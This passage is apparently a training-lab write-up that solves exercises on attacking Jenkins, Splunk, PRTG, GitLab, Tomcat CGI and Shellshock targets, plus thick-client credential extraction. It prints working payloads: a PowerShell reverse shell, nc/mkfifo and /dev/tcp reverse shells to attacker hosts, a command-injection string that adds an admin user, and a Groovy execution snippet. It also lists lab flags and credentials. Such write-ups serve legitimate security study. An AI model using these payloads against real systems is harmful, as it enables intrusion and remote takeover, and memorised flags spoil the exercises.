Figure 35.4 — Lab execution and output verification (Page 35)

[img: Figure 35.5 — Lab execution and output verification (Page 35)]
Figure 35.5 — Lab execution and output verification (Page 35)

### Jenkins - Discovery & Enumeration

Lab Question (Page 36): Log in to the Jenkins instance at http://jenkins.inlanefreight.local:8000. Browse around and submit the version number when you are ready to move on.

Flag / Answer: `2.303.1`

#### Technical Methodology & Exploit Execution:

first, we will do the ‘initial configuration’ on vhost
‘jenkins.inlanefreight.local’.
When done, go in browser to
`http://jenkins.inlanefreight.local:8000`
you will reach a login page:

Enter the credentials admin:admin and Sign in.
When logged, we will get to the main dashboard:

From here there are 2 methods to proceed.
Method 1: go to manage Jenkins on the left:

[img: Figure 36.1 — Lab execution and output verification (Page 36)]
Figure 36.1 — Lab execution and output verification (Page 36)

[img: Figure 36.2 — Lab execution and output verification (Page 36)]
Figure 36.2 — Lab execution and output verification (Page 36)

Then scroll down a bit and go to ‘About Jenkins’:

Where it is explicitly mentions the version.
On the about page, the version is displayed right on the top:

Further down, we can observe the versions of various dependencies.

[img: Figure 37.1 — Lab execution and output verification (Page 37)]
Figure 37.1 — Lab execution and output verification (Page 37)

[img: Figure 37.2 — Lab execution and output verification (Page 37)]
Figure 37.2 — Lab execution and output verification (Page 37)

[img: Figure 37.3 — Lab execution and output verification (Page 37)]
Figure 37.3 — Lab execution and output verification (Page 37)

### Attacking Jenkins

Lab Question (Page 38): Attack the Jenkins target and gain remote code execution. Submit the contents of the flag.txt file in the /var/lib/jenkins3 directory

Flag / Answer: `f33ling_gr00000vy!`

#### Technical Methodology & Exploit Execution:

first, login to the website with the same credentials as the previous
question:

From here, we will use the ‘script console’ to run ‘Apache Groovy’ scripts, For
that we will enter the url path ‘/script’ for the script console:

[img: Figure 38.1 — Lab execution and output verification (Page 38)]
Figure 38.1 — Lab execution and output verification (Page 38)

[img: Figure 38.2 — Lab execution and output verification (Page 38)]
Figure 38.2 — Lab execution and output verification (Page 38)

We will use this chain of commands to obtain the information we need:

```
1
2
3
4
5
6
def cmd = '<my-command>'
def sout = new StringBuffer(), serr = new StringBuffer()
def proc = cmd.execute()
proc.consumeProcessOutput(sout, serr)
proc.waitForOrKill(1000)
println sout
```

For example:

Which tells us we in the right directory to look for the flag.
And running ls confirms the flag existence there:

All we have to do is cat the flag:

[img: Figure 39.1 — Lab execution and output verification (Page 39)]
Figure 39.1 — Lab execution and output verification (Page 39)

[img: Figure 39.2 — Lab execution and output verification (Page 39)]
Figure 39.2 — Lab execution and output verification (Page 39)

[img: Figure 39.3 — Lab execution and output verification (Page 39)]
Figure 39.3 — Lab execution and output verification (Page 39)

[img: Figure 39.4 — Lab execution and output verification (Page 39)]
Figure 39.4 — Lab execution and output verification (Page 39)

### Infrastructure/Network Monitoring Tools

Lab Question (Page 40): Enumerate the Splunk instance as an unauthenticated user. Submit the version number to move on (format 1.2.3).

Flag / Answer: `8.2.2`

#### Technical Methodology & Exploit Execution:

conduct nmap scan on the target, where service determination (-sV)
and port range of 1-10000 (-p 1-10000):

```
1
sudo nmap -sV <target-IP> -p 1-10000
```

We can observe that port 8000 is open – the default port for splunk, and the
service running on it is ssl/http (https). We also pay attention for that the
Splunk is running on Windows OS.
So we enter in the browser the URL
`https://<target-IP>:8000`
and it takes us to a warning page:

[img: Figure 40.1 — Lab execution and output verification (Page 40)]
Figure 40.1 — Lab execution and output verification (Page 40)

[img: Figure 40.2 — Lab execution and output verification (Page 40)]
Figure 40.2 — Lab execution and output verification (Page 40)

Select ‘Advance’ and then ‘Accept the Risk and Continue’.
Then we get to the home page (dashboard) – in it select in the top right ‘Help’
and then ‘About’:

The version will be immediately be revealed:

[img: Figure 41.1 — Lab execution and output verification (Page 41)]
Figure 41.1 — Lab execution and output verification (Page 41)

[img: Figure 41.2 — Lab execution and output verification (Page 41)]
Figure 41.2 — Lab execution and output verification (Page 41)

### Attacking Splunk

Lab Question (Page 42): Attack the Splunk target and gain remote code execution. Submit the contents of the flag.txt file in the c:\loot directory.

Flag / Answer: `l00k_ma_no_AutH!`

#### Technical Methodology & Exploit Execution:

in previous section (Splunk enumeration) – we learned that the
Splunk service is running on Windows OS.
So we will use this GitHub repository to create PowerShell script to grant us
remote code execution.
First we clone the repository:

```
1
git clone https://github.com/0xjpuff/reverse_shell_splunk.git
```

and then enter the created directory:

Let’s observe the run.ps1 Powershell script:

we need to enter the pwnbox IP and port 443 (https) where requested:

[img: Figure 42.1 — Lab execution and output verification (Page 42)]
Figure 42.1 — Lab execution and output verification (Page 42)

[img: Figure 42.2 — Lab execution and output verification (Page 42)]
Figure 42.2 — Lab execution and output verification (Page 42)

[img: Figure 42.3 — Lab execution and output verification (Page 42)]
Figure 42.3 — Lab execution and output verification (Page 42)

#### Technical Methodology & Exploit Execution:

```
1
tar -cvzf updater.tar.gz reverse_shell_splunk/
```

to compress with gzip the content of ‘reverse_shell_splunk/’ directory
(recursively) to an output file ‘updater.tar.gz’:

next, on the splunk dashboard, we go to the apps section by clicking the cog:

On Apps page – select ‘Install app from file’

Insert the tar.gz file created earlier, but don’t upload yet.

[img: Figure 43.1 — Lab execution and output verification (Page 43)]
Figure 43.1 — Lab execution and output verification (Page 43)

[img: Figure 43.2 — Lab execution and output verification (Page 43)]
Figure 43.2 — Lab execution and output verification (Page 43)

[img: Figure 43.3 — Lab execution and output verification (Page 43)]
Figure 43.3 — Lab execution and output verification (Page 43)

#### Technical Methodology & Exploit Execution:

```
1
sudo nc -lnvp 443
```

(the sudo is of course required as 443 is privileged port)

Once we have a listen – we may upload the tar.gz file.
When its done, we will obtain reverse shell:

When shell obtained, we run ‘pwd’ to determine our current location within
the target machine:

[img: Figure 44.1 — Lab execution and output verification (Page 44)]
Figure 44.1 — Lab execution and output verification (Page 44)

[img: Figure 44.2 — Lab execution and output verification (Page 44)]
Figure 44.2 — Lab execution and output verification (Page 44)

[img: Figure 44.3 — Lab execution and output verification (Page 44)]
Figure 44.3 — Lab execution and output verification (Page 44)

Ok it says ‘C:\Windows\system32’ so we need to go back twice, then cd to loot.
Then, we locate and get the flag content:

[img: Figure 45.1 — Lab execution and output verification (Page 45)]
Figure 45.1 — Lab execution and output verification (Page 45)

[img: Figure 45.2 — Lab execution and output verification (Page 45)]
Figure 45.2 — Lab execution and output verification (Page 45)

### PRTG Network Monitor

Lab Question (Page 46): What version of PRTG is running on the target?

Flag / Answer: `18.1.37.13946`

#### Technical Methodology & Exploit Execution:

first we run nmap scan on the target, output the results to xml file
With the command:

```
1
sudo nmap -sV -p- --open -T4 -oA web_discovery <target-IP>
```

There are plenty of ports which are open. And the machine OS is Windows.
We will focus on port 8080 – the PRTG service which is running on the port.
Next, we will use ‘EyeWitness’ to analyze the output xml with the same
command we used in ‘EyeWitness’ section:
eyewitness –web -x web_discovery.xml -d
inlanefreight_eyewitness

[img: Figure 46.1 — Lab execution and output verification (Page 46)]
Figure 46.1 — Lab execution and output verification (Page 46)

Lab Question (Page 47): Attack the PRTG target and gain remote code execution. Submit the contents of the flag.txt file on the administrator Desktop.

Flag / Answer: `WhOs3_m0nit0ring_wH0`

#### Technical Methodology & Exploit Execution:

for this part we will need the login credentials which are provided for
us by the section: prtgadmin:Password123
From here we will work the solution based on this CVE report and this
We will login with the credentials and get to the main dashboard:

[img: Figure 47.1 — Lab execution and output verification (Page 47)]
Figure 47.1 — Lab execution and output verification (Page 47)

[img: Figure 47.2 — Lab execution and output verification (Page 47)]
Figure 47.2 — Lab execution and output verification (Page 47)

Next, we go to account settings - notification

Then we select ‘add new notification’:

From here there are 2 methods to proceed:
Method 1: we register an admin.
On the add notification page, we will name of notification (‘pwn’, for inctance):

And for the real matter – we activate ‘Execute Program’:

We select
Demo exe notification - outfile.ps1
For Program File, And

[img: Figure 48.1 — Lab execution and output verification (Page 48)]
Figure 48.1 — Lab execution and output verification (Page 48)

[img: Figure 48.2 — Lab execution and output verification (Page 48)]
Figure 48.2 — Lab execution and output verification (Page 48)

[img: Figure 48.3 — Lab execution and output verification (Page 48)]
Figure 48.3 — Lab execution and output verification (Page 48)

[img: Figure 48.4 — Lab execution and output verification (Page 48)]
Figure 48.4 — Lab execution and output verification (Page 48)

test.txt;net user prtgadm1 Pwn3d_by_PRTG! /add;net
localgroup administrators prtgadm1 /add
for Parameters, then we Save:
basically we create a user with admin privileges whose username is ‘prtgadm1’
and password is ‘Pwn3d_by_PRTG!’

Looking back at the notifications page – we can confirm the ‘pwn’ indeed
added:

Select it, and then on the right select the bell – ‘Send test notifications’:

Then this window will appear:

We select ok.
When done, we run in our terminal the command to confirm user creation:

[img: Figure 49.1 — Lab execution and output verification (Page 49)]
Figure 49.1 — Lab execution and output verification (Page 49)

[img: Figure 49.2 — Lab execution and output verification (Page 49)]
Figure 49.2 — Lab execution and output verification (Page 49)

[img: Figure 49.3 — Lab execution and output verification (Page 49)]
Figure 49.3 — Lab execution and output verification (Page 49)

[img: Figure 49.4 — Lab execution and output verification (Page 49)]
Figure 49.4 — Lab execution and output verification (Page 49)

#### Technical Methodology & Exploit Execution:

get Users\Administrator\Desktop\flag.txt

[img: Figure 50.1 — Lab execution and output verification (Page 50)]
Figure 50.1 — Lab execution and output verification (Page 50)

[img: Figure 50.2 — Lab execution and output verification (Page 50)]
Figure 50.2 — Lab execution and output verification (Page 50)

[img: Figure 50.3 — Lab execution and output verification (Page 50)]
Figure 50.3 — Lab execution and output verification (Page 50)

### Reverse Shell Method

Now on our own pwnbox machine, we run ‘ls’ to confirm flag existence:

Flag existence confirm, now all we have to do is to get it with ‘cat’:

Method 2: obtain reverse shell:
For this method this guide helped a lot (there is also Metasploit method there
but I did not implement it).
First, we add a new notification like the previous method (called shell)
But this time, in parameters – we add this reverse shell PowerShell script:

```
1
shell;"$client = New-Object System.Net.Sockets.TCPClient('<pwnbox-IP>',<pwnbox-port>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

Make sure to change `<pwnbox-IP>` to attacker machine IP, and same with `<pwnbox-port>`:

[img: Figure 51.1 — Lab execution and output verification (Page 51)]
Figure 51.1 — Lab execution and output verification (Page 51)

[img: Figure 51.2 — Lab execution and output verification (Page 51)]
Figure 51.2 — Lab execution and output verification (Page 51)

[img: Figure 51.3 — Lab execution and output verification (Page 51)]
Figure 51.3 — Lab execution and output verification (Page 51)

[img: Figure 51.4 — Lab execution and output verification (Page 51)]
Figure 51.4 — Lab execution and output verification (Page 51)

Before we run it (with the same method) – we open netcat listener (make sure
it is the same port as the port in the picture above)

```
1
sudo nc -lnvp 5656
```

When the listener is active, run the notification:

With the same method.
And we got a connection:

First, we run to get to the desired path:

```
1
cd c:\Users\Administrator\Desktop
```

Then – cat the flag:

*Note: I aided here with the guide in the beginning of the question.
And here are other sources good for generating reverse shall in various
methods: source1 and source2

[img: Figure 52.1 — Lab execution and output verification (Page 52)]
Figure 52.1 — Lab execution and output verification (Page 52)

[img: Figure 52.2 — Lab execution and output verification (Page 52)]
Figure 52.2 — Lab execution and output verification (Page 52)

[img: Figure 52.3 — Lab execution and output verification (Page 52)]
Figure 52.3 — Lab execution and output verification (Page 52)

[img: Figure 52.4 — Lab execution and output verification (Page 52)]
Figure 52.4 — Lab execution and output verification (Page 52)

[img: Figure 52.5 — Lab execution and output verification (Page 52)]
Figure 52.5 — Lab execution and output verification (Page 52)

### Management

Lab Question (Page 53): Find your way into the osTicket instance and submit the password sent from the Customer Support Agent to the customer Charles Smithson .

Flag / Answer: `Inlane_welcome!`

#### Technical Methodology & Exploit Execution:

first, we will do the ‘initial configuration’ on vhost
‘support.inlanefreight.local’.

Then, enter the website on browser:

Go to Sign-in in top-right corner.
when on sign-in page, sign in as agent:

[img: Figure 53.1 — Lab execution and output verification (Page 53)]
Figure 53.1 — Lab execution and output verification (Page 53)

[img: Figure 53.2 — Lab execution and output verification (Page 53)]
Figure 53.2 — Lab execution and output verification (Page 53)

It will take us to agent login interface:

The module had provided us with the credentials: kevin@inlanefreight.local:
Fish1ng_s3ason! (short explanation, the module created faked credentials
supposedly leaked from dehashed service, which kevin’s email and password
works.

Anyway let’s log in:

We get to Kevin tickets, there, go to users:

[img: Figure 54.1 — Lab execution and output verification (Page 54)]
Figure 54.1 — Lab execution and output verification (Page 54)

[img: Figure 54.2 — Lab execution and output verification (Page 54)]
Figure 54.2 — Lab execution and output verification (Page 54)

[img: Figure 54.3 — Lab execution and output verification (Page 54)]
Figure 54.3 — Lab execution and output verification (Page 54)

We observe Charles Smithson ticket, let’s open it:

We see he has a single ticket ‘VPN password reset’ under his name.
When opening it, scroll down and you will find the answer:

[img: Figure 55.1 — Lab execution and output verification (Page 55)]
Figure 55.1 — Lab execution and output verification (Page 55)

[img: Figure 55.2 — Lab execution and output verification (Page 55)]
Figure 55.2 — Lab execution and output verification (Page 55)

[img: Figure 55.3 — Lab execution and output verification (Page 55)]
Figure 55.3 — Lab execution and output verification (Page 55)

### Gitlab - Discovery & Enumeration

Lab Question (Page 56): Enumerate the GitLab instance at http://gitlab.inlanefreight.local. What is the version number?

Flag / Answer: `13.10.2`

#### Technical Methodology & Exploit Execution:

first, we will do the ‘initial configuration’ on vhost
‘gitlab.inlanefreight.local’.
Then we enter the URL in the browser, it immediately  takes us to sign-in:

the first place we will look is help at the bottom of the page:

But upon inspecting the help page, we see nothing of worth:

[img: Figure 56.1 — Lab execution and output verification (Page 56)]
Figure 56.1 — Lab execution and output verification (Page 56)

[img: Figure 56.2 — Lab execution and output verification (Page 56)]
Figure 56.2 — Lab execution and output verification (Page 56)

[img: Figure 56.3 — Lab execution and output verification (Page 56)]
Figure 56.3 — Lab execution and output verification (Page 56)

So we opt to register an account:

→

Enter your user and register:

When done, we will go to the dashboard of our fresh created user, now it
would be a good time to re-visit help:
→

[img: Figure 57.1 — Lab execution and output verification (Page 57)]
Figure 57.1 — Lab execution and output verification (Page 57)

[img: Figure 57.2 — Lab execution and output verification (Page 57)]
Figure 57.2 — Lab execution and output verification (Page 57)

[img: Figure 57.3 — Lab execution and output verification (Page 57)]
Figure 57.3 — Lab execution and output verification (Page 57)

[img: Figure 57.4 — Lab execution and output verification (Page 57)]
Figure 57.4 — Lab execution and output verification (Page 57)

[img: Figure 57.5 — Lab execution and output verification (Page 57)]
Figure 57.5 — Lab execution and output verification (Page 57)

Lab Question (Page 58): Find the PostgreSQL database password in the example project.

Flag / Answer: `postgres`

#### Technical Methodology & Exploit Execution:

go to main dashboard, scroll down a bit and select explore projects:

On project page, select all and then inlanefriehgt dev:

As it is development, it is plausible that password may have been left in the
configuration files, let’s inspect it:

As we look down

[img: Figure 58.1 — Lab execution and output verification (Page 58)]
Figure 58.1 — Lab execution and output verification (Page 58)

[img: Figure 58.2 — Lab execution and output verification (Page 58)]
Figure 58.2 — Lab execution and output verification (Page 58)

[img: Figure 58.3 — Lab execution and output verification (Page 58)]
Figure 58.3 — Lab execution and output verification (Page 58)

The phpunit_pgsql.xml file looks interesting:

We can immediately spot the ‘postgres’ database and the ‘db_password’.

[img: Figure 59.1 — Lab execution and output verification (Page 59)]
Figure 59.1 — Lab execution and output verification (Page 59)

[img: Figure 59.2 — Lab execution and output verification (Page 59)]
Figure 59.2 — Lab execution and output verification (Page 59)

### Attacking GitLab

Lab Question (Page 60): Find another valid user on the target GitLab instance.

Flag / Answer: `DEMO`

#### Technical Methodology & Exploit Execution:

we will run user enumeration, for that we will use this bash provided
tool (there is also this equivalent python tool but I didn’t use it).
For that we will create a sh file, grant it execution permissions:

And paste the content to it with nano.
Now we also need a wordlist, we will head to the question hint (‘Use a wordlist
from Seclists (in /opt/useful/SecLists/Usernames on the Pwnbox).’)
and we run the command:

```
1
./gitlab_userenum.sh --url
```

`http://gitlab.inlanefreight.local:8081/ --userlist`
/opt/useful/SecLists/Usernames/cirt-default-usernames.txt|

```
1
grep exists
```

After several seconds, we get the answer:

(root is the default admin username ofcourse, not the username we seek)

Lab Question: Gain remote code execution on the GitLab instance. Submit the flag in the directory you land in.

Flag / Answer: `s3cure_y0ur_Rep0s!`

#### Technical Methodology & Exploit Execution:

For that we will use this vulnerability which allows RCE on gitlab
version smaller than 13.10.3, and this python exploit of the vulnerability.
So first we create a file called ‘gitlab_13_10_2_rce.py’ and put the python
script in it.

[img: Figure 60.1 — Lab execution and output verification (Page 60)]
Figure 60.1 — Lab execution and output verification (Page 60)

[img: Figure 60.2 — Lab execution and output verification (Page 60)]
Figure 60.2 — Lab execution and output verification (Page 60)

#### Technical Methodology & Exploit Execution:

```
1
nc -lnvp 4444
```

when we have a listener on, we run the command:

```
1
2
3
4
5
python3 gitlab_13_10_2_rce.py -t
http://gitlab.inlanefreight.local:8081 -u mrb3n -p password1
-c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc
`<pwnbox-IP>` 8443 >/tmp/f '
running the script..
```

And we got shell:

Now all we have to do is find and get the flag’s content:

[img: Figure 61.1 — Lab execution and output verification (Page 61)]
Figure 61.1 — Lab execution and output verification (Page 61)

[img: Figure 61.2 — Lab execution and output verification (Page 61)]
Figure 61.2 — Lab execution and output verification (Page 61)

[img: Figure 61.3 — Lab execution and output verification (Page 61)]
Figure 61.3 — Lab execution and output verification (Page 61)

[img: Figure 62.1 — Lab execution and output verification (Page 62)]
Figure 62.1 — Lab execution and output verification (Page 62)

### Common Gateway Interfaces

Lab Question (Page 63): After running the URL Encoded ‘whoami’ payload, what user is tomcat running as?

Flag / Answer: `feldspar\omen`

#### Technical Methodology & Exploit Execution:

first, we need to run nmap on our target machine to determine In
which port tomcat is running on. We will use the command:

```
1
nmap -p 1-10000 -sV <TargetIP> --open
```

*scan ports 1-10000 with service/version inspection (-sV):

The relevant finding for our needs is Apache Tomcat 9.0.17 running on port
8080, running of Windows machine.
Now we will base our attack on this CVE-2019-0232 vulnerability, which allows
RCE on Apache tomcat up to version 9.0.17 with CGI (Common Gateway
Interface, protocol for web servers to execute external programs)
For that we will run ffuf web enumation tool, targeting /cgi/FUZZ.cmd
(targeting the default directory of CGI with fuzzing attack:

```
1
2
ffuf -w /usr/share/dirb/wordlists/common.txt -u
http://<target-IP>:8080/cgi/FUZZ.bat | grep 200
```

the results we filtering for http status code 200 (SUCSESS)

[img: Figure 63.1 — Lab execution and output verification (Page 63)]
Figure 63.1 — Lab execution and output verification (Page 63)

[img: Figure 63.2 — Lab execution and output verification (Page 63)]
Figure 63.2 — Lab execution and output verification (Page 63)

now let’s enter
`http://<target-IP>:8080/cgi/welcome.bat`
in the browser URL:

We got this message.
But as this page is vulnerable for RCE, we can inject commands to the URL like
this, in this example we run ‘cd’ (windows version of pwd):
`http://<target-IP>:8080/cgi/welcome.bat?&dir`

We we got what we wanted.
Now let’s try get the whoami:

No output:

[img: Figure 64.1 — Lab execution and output verification (Page 64)]
Figure 64.1 — Lab execution and output verification (Page 64)

[img: Figure 64.2 — Lab execution and output verification (Page 64)]
Figure 64.2 — Lab execution and output verification (Page 64)

[img: Figure 64.3 — Lab execution and output verification (Page 64)]
Figure 64.3 — Lab execution and output verification (Page 64)

[img: Figure 64.4 — Lab execution and output verification (Page 64)]
Figure 64.4 — Lab execution and output verification (Page 64)

We run the command set – someone removed the ‘PATH’ environment
variable, required for many of the default cmd exe such as ‘whoami’.
So, we need to enter the whoami.exe path manually to the URL:

Not working, the URL cant encode the character ‘:’ , ‘'.
We will convert the characters to its URL encoding based on their ASCII value:
‘:’ to %3A, and ‘' to ‘5C’

*from asciitable
The end result:
`http://<target-IP>:8080/cgi/welcome.bat?`
&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe

[img: Figure 65.1 — Lab execution and output verification (Page 65)]
Figure 65.1 — Lab execution and output verification (Page 65)

[img: Figure 65.2 — Lab execution and output verification (Page 65)]
Figure 65.2 — Lab execution and output verification (Page 65)

[img: Figure 65.3 — Lab execution and output verification (Page 65)]
Figure 65.3 — Lab execution and output verification (Page 65)

[img: Figure 65.4 — Lab execution and output verification (Page 65)]
Figure 65.4 — Lab execution and output verification (Page 65)

Lab Question (Page 66): Enumerate the host, exploit the Shellshock vulnerability, and submit the contents of the flag.txt file located on the server.

Flag / Answer: `Sh3ll_Sh0cK_123`

#### Technical Methodology & Exploit Execution:

this method is also used by exploiting the CGI system, this time with
‘shellshock’ CVE-2014-6271 vulnerability, which by using environment variable,
may execute unintentional commands.
For that, we will first run gobuster path enumation with this command:

```
1
gobuster dir -u http://<target-IP>/cgi-bin/ -w /usr/share/wordlists/dirb/small.txt -x cgi
```

we get this result:

We have a possible path ‘/access.cgi’, however its size is 0.. mmm…
We will try to test the path with the shellshock vulnerability, for test, we will try
this command:

```
1
2
curl -H 'User-Agent: () { :; }; echo ; echo ; pwd' bash -s
:'' http://`<target-IP>`/cgi-bin/access.cgi
```

[img: Figure 66.1 — Lab execution and output verification (Page 66)]
Figure 66.1 — Lab execution and output verification (Page 66)

[img: Figure 66.2 — Lab execution and output verification (Page 66)]
Figure 66.2 — Lab execution and output verification (Page 66)

#### Technical Methodology & Exploit Execution:

```
1
curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/`<attacker-IP>`/5656 0>&1
```

where the ‘pwd’ was:

[img: Figure 67.1 — Lab execution and output verification (Page 67)]
Figure 67.1 — Lab execution and output verification (Page 67)

[img: Figure 67.2 — Lab execution and output verification (Page 67)]
Figure 67.2 — Lab execution and output verification (Page 67)

[img: Figure 67.3 — Lab execution and output verification (Page 67)]
Figure 67.3 — Lab execution and output verification (Page 67)

```
1
curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/<attacker-IP>/5656 0>&1' http://<target-IP>/cgi-bin/access.cgi
```

Let’s see the listener:

We got shell!
From here obtaining the flag is simply a matter of ‘ls’ and ‘cat’:

[img: Figure 68.1 — Lab execution and output verification (Page 68)]
Figure 68.1 — Lab execution and output verification (Page 68)

[img: Figure 68.2 — Lab execution and output verification (Page 68)]
Figure 68.2 — Lab execution and output verification (Page 68)

[img: Figure 68.3 — Lab execution and output verification (Page 68)]
Figure 68.3 — Lab execution and output verification (Page 68)

### Thick Client Applications

Lab Question (Page 69): Perform an analysis of C:\Apps\Restart-OracleService.exe and identify the credentials hidden within its source code. Submit the answer using the format username:password.

Flag / Answer: `svc_oracle:#oracle_s3rV1c3!2010`

#### Technical Methodology & Exploit Execution:

we will login to the windows machine with this rdp command:

```
1
xfreerdp /u:cybervaca /p:'&aue%C)}6g-d{w' /v:<Target IP> /dynamic-resolution
```

Upon activating the Windows machine, we are being greeted by various
analysis tools for various purposes, especially for inspecting programs:

now we need to extract the credential from this program:

First I tried running ‘strings’ on it to find useful strings of username and
password but it did no good..

[img: Figure 69.1 — Lab execution and output verification (Page 69)]
Figure 69.1 — Lab execution and output verification (Page 69)

[img: Figure 69.2 — Lab execution and output verification (Page 69)]
Figure 69.2 — Lab execution and output verification (Page 69)

[img: Figure 69.3 — Lab execution and output verification (Page 69)]
Figure 69.3 — Lab execution and output verification (Page 69)

[img: Figure 69.4 — Lab execution and output verification (Page 69)]
Figure 69.4 — Lab execution and output verification (Page 69)

dnSpy (.NET decompiler) tool also didn’t help much so the next step was to
dynamically analysis with process monitor.
We will open process monitor, and enable the following filter:

When the filter is on, we run the ‘Restart-OracleService.exe’

The program itself didn’t display any output, let’s see the process monitor
analysis:

It seems like a lot of activity,
First, let’s confirm there is no network activity:

Ok that’s good enough,

[img: Figure 70.1 — Lab execution and output verification (Page 70)]
Figure 70.1 — Lab execution and output verification (Page 70)

[img: Figure 70.2 — Lab execution and output verification (Page 70)]
Figure 70.2 — Lab execution and output verification (Page 70)

[img: Figure 70.3 — Lab execution and output verification (Page 70)]
Figure 70.3 — Lab execution and output verification (Page 70)

[img: Figure 70.4 — Lab execution and output verification (Page 70)]
Figure 70.4 — Lab execution and output verification (Page 70)

Now we will inspect file system activity:

Ok let’s inspect further the activity:

There seem to be activity in this ‘Temp\2’, we will open the folder path (don’t
forget to enable ‘view hidden items’):

Except a single file (which does not appear with the process monitor activity,
there is nothing – it seems the files are deleted at the end of the process
execution.
We have to run the program again, but this time, we will disable content
deletion from the folder first.

[img: Figure 71.1 — Lab execution and output verification (Page 71)]
Figure 71.1 — Lab execution and output verification (Page 71)

[img: Figure 71.2 — Lab execution and output verification (Page 71)]
Figure 71.2 — Lab execution and output verification (Page 71)

[img: Figure 71.3 — Lab execution and output verification (Page 71)]
Figure 71.3 — Lab execution and output verification (Page 71)

This is how it is done:

And after we run the program again, we get these files within the ‘Temp\2’
path:

[img: Figure 72.1 — Lab execution and output verification (Page 72)]
Figure 72.1 — Lab execution and output verification (Page 72)

[img: Figure 72.2 — Lab execution and output verification (Page 72)]
Figure 72.2 — Lab execution and output verification (Page 72)

[img: Figure 72.3 — Lab execution and output verification (Page 72)]
Figure 72.3 — Lab execution and output verification (Page 72)

[img: Figure 72.4 — Lab execution and output verification (Page 72)]
Figure 72.4 — Lab execution and output verification (Page 72)

The ‘F9A.tmp’ is an empty file, let’s check the ‘FTA.bat’ batch file, we will right
click it and select ‘edit’:

There are operations committed upon those files, and then they are deleted.
We will remove the del commands, and re-run the .bat file:

These 2 files were created in ‘\ProgramData’:

Oracle.txt is some long base64 string:

[img: Figure 73.1 — Lab execution and output verification (Page 73)]
Figure 73.1 — Lab execution and output verification (Page 73)

[img: Figure 73.2 — Lab execution and output verification (Page 73)]
Figure 73.2 — Lab execution and output verification (Page 73)

[img: Figure 73.3 — Lab execution and output verification (Page 73)]
Figure 73.3 — Lab execution and output verification (Page 73)

[img: Figure 73.4 — Lab execution and output verification (Page 73)]
Figure 73.4 — Lab execution and output verification (Page 73)

Now let’s inspect the PowerShell ‘monta.ps1’ script:

We read the oracle.txt, decode it from base64 and write the output to restart-

```
1
service.exe.
```

We need the restart-service.exe, let’s run the powershell script:

I had to open PowerShell as administrator for it to run, not sure why I didn’t
linger on it
We got this executable as output:

We will run it while using process monitor
First we modify the process monitor filters:

So, it will display the restart-service.exe and won’t display the original process.
Let’s run the restart-service.exe:

[img: Figure 74.1 — Lab execution and output verification (Page 74)]
Figure 74.1 — Lab execution and output verification (Page 74)

[img: Figure 74.2 — Lab execution and output verification (Page 74)]
Figure 74.2 — Lab execution and output verification (Page 74)

[img: Figure 74.3 — Lab execution and output verification (Page 74)]
Figure 74.3 — Lab execution and output verification (Page 74)

[img: Figure 74.4 — Lab execution and output verification (Page 74)]
Figure 74.4 — Lab execution and output verification (Page 74)

[img: Figure 74.5 — Lab execution and output verification (Page 74)]
Figure 74.5 — Lab execution and output verification (Page 74)

The inspection of process monitor didn’t show anything interesting.
Let’s inspect the process with ‘x64dbg’:

When its open, we go to ‘Options’ → ‘Preferences’:

There, we will check only ‘exit breakpoint’:

[img: Figure 75.1 — Lab execution and output verification (Page 75)]
Figure 75.1 — Lab execution and output verification (Page 75)

[img: Figure 75.2 — Lab execution and output verification (Page 75)]
Figure 75.2 — Lab execution and output verification (Page 75)

[img: Figure 75.3 — Lab execution and output verification (Page 75)]
Figure 75.3 — Lab execution and output verification (Page 75)

Then we go to file → open and then select our restart-service.exe:

We get a lot of data,
We go to memory map:

Pay attention to the marked line:

[img: Figure 76.1 — Lab execution and output verification (Page 76)]
Figure 76.1 — Lab execution and output verification (Page 76)

[img: Figure 76.2 — Lab execution and output verification (Page 76)]
Figure 76.2 — Lab execution and output verification (Page 76)

[img: Figure 76.3 — Lab execution and output verification (Page 76)]
Figure 76.3 — Lab execution and output verification (Page 76)

Memory dump type map, with both read and write permission suggests it
could be a place to store hard coded credentials
*better explanation from the section:
*
We will dump the memory section to file:

[img: Figure 77.1 — Lab execution and output verification (Page 77)]
Figure 77.1 — Lab execution and output verification (Page 77)

[img: Figure 77.2 — Lab execution and output verification (Page 77)]
Figure 77.2 — Lab execution and output verification (Page 77)

[img: Figure 77.3 — Lab execution and output verification (Page 77)]
Figure 77.3 — Lab execution and output verification (Page 77)

Let’s run strings64.exe on the file we just saved:

Among other files there are these:

We are dealing with .NET executable.
Now we will use the de4dot - .NET deobfuscator and depacker:

a ‘cleaned’ version of the file were created as output (xxxx-cleaned.bin).

[img: Figure 78.1 — Lab execution and output verification (Page 78)]
Figure 78.1 — Lab execution and output verification (Page 78)

[img: Figure 78.2 — Lab execution and output verification (Page 78)]
Figure 78.2 — Lab execution and output verification (Page 78)

[img: Figure 78.3 — Lab execution and output verification (Page 78)]
Figure 78.3 — Lab execution and output verification (Page 78)

[img: Figure 78.4 — Lab execution and output verification (Page 78)]
Figure 78.4 — Lab execution and output verification (Page 78)

that we can run on dnSpy – drag the cleaned.bin file to the dnSpy,
and when done – observe the ‘runas’ folder ,open it and get to the Main
function:

All we have left to do is to get the username from line 10, and the password it’s
easy to see it’s the text variable in line 13, appended char by char to the
password field in line 20.

[img: Figure 79.1 — Lab execution and output verification (Page 79)]
Figure 79.1 — Lab execution and output verification (Page 79)

Lab Question (Page 80): What is the IP address of the eth0 interface under the ServerStatus → Ipconfig tab in the fatty-client application?

Flag / Answer: `172.28.0.3`

#### Technical Methodology & Exploit Execution:

we will login to the windows machine with this rdp command:

```
1
xfreerdp /u:cybervaca /p:'&aue%C)}6g-d{w' /v:<Target IP> /dynamic-resolution
```

when the windows machine is up – we will go to the path ‘C:\Apps’:

We see the app ‘fatty-client.jar’.

Before we proceed – the section provided us with some notes:

Now, when opening the application with double click, entering the provided
credentials from the note above and attempting to login, we get connection
error:

Let’s try to connect again, but this time with Wireshark on:

